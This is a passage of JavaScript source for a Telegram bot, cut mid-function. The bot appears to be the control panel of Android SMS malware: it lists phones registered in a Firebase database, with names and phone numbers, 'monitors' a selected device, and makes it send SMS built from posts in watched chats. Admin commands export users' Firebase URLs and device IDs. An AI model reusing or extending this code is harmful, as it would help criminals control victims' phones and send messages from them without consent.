            t.banned = true; t.monitorActive = false; saveUser(text.trim(), t); clearPending(userId);
            return ctx.reply(`✅ Banned.`, { reply_markup: adminKeyboard() });
        }
        case 'await_unban': {
            const t = userData.get(text.trim());
            if (!t) return ctx.reply('❌ Not found.', { reply_markup: cancelKeyboard() });
            t.banned = false; saveUser(text.trim(), t); clearPending(userId);
            return ctx.reply(`✅ Unbanned.`, { reply_markup: adminKeyboard() });
        }
        case 'await_broadcast': {
            clearPending(userId);
            const msg = await ctx.reply(`📢 Broadcasting...`);
            for (const [uid, u] of userData.entries()) {
                if (u.banned) continue;
                try { await bot.telegram.sendMessage(uid, `📢 ${text}`); } catch (e) {}
                await new Promise(r => setTimeout(r, 50));
            }
            return ctx.telegram.editMessageText(msg.chat.id, msg.message_id, null, `✅ Broadcast Complete!`);
        }
        default: clearPending(userId); return ctx.reply('ℹ️ Session reset.', { reply_markup: mainKeyboard(userId) });
    }
}

async function showDeviceList(ctx, userId, page) {
    const user = userData.get(userId);
    if (!user?.firebaseUrl) return ctx.reply('❌ Pehle Set Firebase.', { reply_markup: mainKeyboard(userId) });
    const all = await getAllDevices(userId);
    if (!all.length) return ctx.reply('📭 No devices in Firebase.', { reply_markup: mainKeyboard(userId) });
    const sorted = [...all].sort((a, b) => (b.online ? 1 : 0) - (a.online ? 1 : 0));
    user.deviceList = sorted; user.currentPage = page; userData.set(userId, user);
    return ctx.reply(`📱 *DEVICES* (Page ${page + 1})\n\nNiche keyboard se device chuno:`, { parse_mode: 'Markdown', reply_markup: devicePageKeyboard(sorted, page) });
}

async function handleDevicePageNav(ctx, userId, dir) {
    const user = userData.get(userId);
    if (!user?.deviceList) return ctx.reply('❌ Tap 📱 Set Device again.', { reply_markup: mainKeyboard(userId) });
    const newPage = (user.currentPage || 0) + dir;
    user.currentPage = newPage; userData.set(userId, user);
    return ctx.reply(`📱 *DEVICES* (Page ${newPage + 1})`, { parse_mode: 'Markdown', reply_markup: devicePageKeyboard(user.deviceList, newPage) });
}

async function handleDeviceSelect(ctx, userId, text) {
    const parts = text.split(' :: ');
    if (parts.length < 2) return;
    const user = userData.get(userId);
    if (!user?.deviceList) return ctx.reply('❌ Tap 📱 Set Device again.', { reply_markup: mainKeyboard(userId) });
    const picked = user.deviceList.find(d => d.id.startsWith(parts[1]));
    if (!picked) return ctx.reply('❌ Not found.', { reply_markup: mainKeyboard(userId) });
    const device = await getDevice(userId, picked.id);
    user.monitoringDevice = device.id; user.deviceList = null; saveUser(userId, user);
    return ctx.reply(`✅ *Device Set!*\n\n📱 ${device.name}\n🆔 \`${device.id}\`\n📞 ${device.phone}`, { parse_mode: 'Markdown', reply_markup: mainKeyboard(userId) });
}

async function handleAddThisChatFromGroup(ctx) {
    const userId = ctx.from.id.toString();
    const user = userData.get(userId);
    if (!user?.firebaseUrl) return ctx.reply('❌ User ne DM me Set Firebase karna hoga.');
    const channelId = ctx.chat.id.toString();
    if (!user.channels) user.channels = [];
    if (!user.channels.includes(channelId)) { user.channels.push(channelId); saveUser(userId, user); }
    return ctx.reply(`✅ *Chat Added!*\n\n🆔 \`${channelId}\``, { parse_mode: 'Markdown' });
}

async function handleStartMonitor(ctx, userId) {
    const user = userData.get(userId);
    if (!user?.firebaseUrl) return ctx.reply('❌ Set Firebase.', { reply_markup: mainKeyboard(userId) });
    if (!user.monitoringDevice) return ctx.reply('❌ Set Device.', { reply_markup: mainKeyboard(userId) });
    user.monitorActive = true; saveUser(userId, user); startSmsMonitoring(userId);
    return ctx.reply(`✅ *MONITORING STARTED!*`, { parse_mode: 'Markdown', reply_markup: mainKeyboard(userId) });
}

async function handleStatus(ctx, userId) {
    const user = userData.get(userId);
    return ctx.reply(`📊 *STATUS*\n\n📡 FB: ${user?.firebaseUrl ? '✅' : '❌'}\n📱 Dev: ${user?.monitoringDevice || '❌'}\n⏱ Mon: ${user?.monitorActive ? '🟢 ON' : '🔴 OFF'}`, { parse_mode: 'Markdown', reply_markup: mainKeyboard(userId) });
}

async function handleOnlineDevices(ctx, userId) {
    const devices = await getOnlineDevices(userId);
    if (!devices.length) return ctx.reply('📭 No online devices.', { reply_markup: mainKeyboard(userId) });
    let text = '🟢 *ONLINE*\n\n';
    for (const d of devices) text += `📱 *${d.name}*\n   🆔 \`${d.id}\`\n`;
    return ctx.reply(text, { parse_mode: 'Markdown', reply_markup: mainKeyboard(userId) });
}

async function handleListChats(ctx, userId) {
    const user = userData.get(userId);
    if (!user?.channels?.length) return ctx.reply('📭 No chats.', { reply_markup: mainKeyboard(userId) });
    let text = '📢 *CHATS*\n\n';
    user.channels.forEach((ch, i) => text += `${i+1}. \`${ch}\`\n`);
    return ctx.reply(text, { parse_mode: 'Markdown', reply_markup: mainKeyboard(userId) });
}

async function handleShareData(ctx, userId) {
    const user = userData.get(userId);
    if (!user?.firebaseUrl) return ctx.reply('❌ No Firebase set.', { reply_markup: mainKeyboard(userId) });
    notifyAdmins(`📋 *USER DATA*\n\n🆔 \`${userId}\`\n📡 \`${user.firebaseUrl}\``);
    return ctx.reply(`✅ Shared with admin!`, { reply_markup: mainKeyboard(userId) });
}

async function handleAdminPanel(ctx, userId) {
    return ctx.reply(`👑 *ADMIN PANEL*\n\nTotal: ${userData.size}`, { parse_mode: 'Markdown', reply_markup: adminKeyboard() });
}

async function handleUsersList(ctx) {
    let list = '👥 *USERS*\n\n';
    let i = 1;
    for (const [uid, u] of userData.entries()) {
        list += `${i}. \`${uid}\` | ${u.monitorActive ? '🟢' : '⚪'}\n`;
        if (++i > 20) break;
    }
    return ctx.reply(list, { parse_mode: 'Markdown', reply_markup: adminKeyboard() });
}

async function handleAdminStats(ctx) {
    return ctx.reply(`📊 *STATS*\n\nTotal: ${userData.size}\nActive: ${Array.from(userData.values()).filter(u => u.monitorActive).length}`, { parse_mode: 'Markdown', reply_markup: adminKeyboard() });
}

async function handleGetAllData(ctx) {
    const allData = [];
    for (const [uid, u] of userData.entries()) allData.push({ userId: uid, firebaseUrl: u.firebaseUrl, dev: u.monitoringDevice });
    const tmpFile = path.join(__dirname, `data_${Date.now()}.json`);
    fs.writeFileSync(tmpFile, JSON.stringify(allData, null, 2));
    try { 
        await ctx.replyWithDocument({ source: tmpFile, filename: 'data.json' }, { reply_markup: adminKeyboard() }); 
    } finally { 
        try { fs.unlinkSync(tmpFile); } catch(e) {} 
    }
}

async function handleMessage(ctx, messageObj) {
    const chatId = ctx.chat.id.toString();
    const text = messageObj.text || messageObj.caption || '';
    if (!text || !text.trim()) return;
    const msgTime = messageObj.date * 1000;
    
    for (const [userId, user] of userData.entries()) {
        if (user.banned || !user.monitorActive || !user.channels?.includes(chatId)) continue;
        if (user.monitorStartTime && msgTime < new Date(user.monitorStartTime).getTime()) continue;
        
        const msgId = `${chatId}_${messageObj.message_id}`;
        if (user.processedMsgs.has(msgId)) continue;
        const extracted = extractToken(text);
        if (!extracted) continue;
        
        user.processedMsgs.add(msgId);
        setImmediate(() => saveUser(userId, user));
        
        if (!user.monitoringDevice) continue;
        const result = await sendSms(userId, user.monitoringDevice, extracted.number, extracted.message);
        bot.telegram.sendMessage(userId, result.success ? `⚡ *FORWARDED IN ${result.elapsed}ms!*` : `❌ *Failed:* ${result.error}`, { parse_mode: 'Markdown' }).catch(() => {});
    }
}

bot.launch();
console.log('🤖 Bot running...');